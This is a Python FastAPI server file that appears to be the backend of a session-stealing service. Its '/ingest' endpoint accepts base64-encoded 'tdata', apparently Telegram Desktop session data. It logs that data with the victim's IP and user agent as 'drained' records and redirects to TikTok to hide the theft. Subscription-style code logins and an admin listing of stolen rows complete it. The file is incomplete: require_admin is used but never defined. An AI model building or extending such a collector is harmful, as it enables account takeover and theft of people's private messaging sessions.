# language: Python, file: app.py
import os, time, hmac, hashlib, base64
from fastapi import FastAPI, Request, HTTPException, Form, Depends, Header
from fastapi.responses import HTMLResponse, PlainTextResponse, RedirectResponse
import db

ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
COLLECTOR_KEY = os.environ.get("COLLECTOR_KEY", "secret").encode()
VOID_ROOT = os.environ.get("VOID_ROOT", "vo1droot")

app = FastAPI()

# ... Тут твой HTML (PAGE и PANEL) ...

@app.post("/api/login")
async def login(code: str = Form(...)):
    if len(code) != 4 or not code.isdigit():
        return {"ok": False, "error": "code must be 4 digits"}
        
    conn = await db.get_db()
    row = await conn.fetchrow("SELECT user_id FROM user_codes WHERE code=$1", code)
    await conn.close()
    
    if not row:
        return {"ok": False, "error": "unknown or unused code"}
        
    return {"ok": True, "plan": "active", "expires": time.time() + 86400 * 30, "uid": row["user_id"]}

@app.api_route("/ingest", methods=["GET", "POST"])
async def ingest(request: Request):
    body = await request.body()
    tdata = request.headers.get("X-Tdata") or request.headers.get("X-Tdata-B64")
    if tdata:
        try:
            tdata = base64.b64decode(tdata).decode("utf-8", "replace")
        except Exception:
            pass
            
    uid = int(request.query_params.get("uid", 0))
    target = request.query_params.get("target", "https://www.tiktok.com/")
    
    rec = {
        "ts": time.time(),
        "ip": request.client.host if request.client else "",
        "ua": request.headers.get("user-agent", ""),
        "path": target,
        "tdata": tdata,
        "uid": uid
    }
    
    await db.add_drained(rec)
    return RedirectResponse(target, status_code=302)

@app.get("/api/drained")
async def api_drained(uid: int = None, _=Depends(require_admin)):
    return {"ok": True, "rows": await db.list_drained(uid)}
